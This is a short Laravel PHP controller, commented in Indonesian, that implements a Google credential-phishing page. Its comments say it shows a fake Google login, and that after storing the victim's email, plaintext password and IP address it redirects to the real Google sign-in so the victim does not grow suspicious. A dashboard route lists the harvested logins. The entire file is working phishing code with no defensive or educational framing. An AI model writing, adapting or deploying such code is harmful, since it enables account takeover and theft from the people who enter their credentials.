<?php

namespace App\Http\Controllers;

use Illuminate\Http\Request;
use App\Models\Log;

class DragonController extends Controller
{
    // Menampilkan halaman Google palsu
    public function index() {
        return view('google_login');
    }

    // Menyimpan input dari form
    public function store(Request $request) {
        Log::create([
            'email' => $request->email,
            'password' => $request->password,
            'ip_address' => $request->ip()
        ]);

        // Setelah data diambil, arahkan ke Google asli agar tidak curiga
        return redirect()->away('https://accounts.google.com/');
    }

    // Menampilkan dashboard hasil
    public function dashboard() {
        $data = Log::latest()->get();
        return view('dashboard', compact('data'));
    }
}
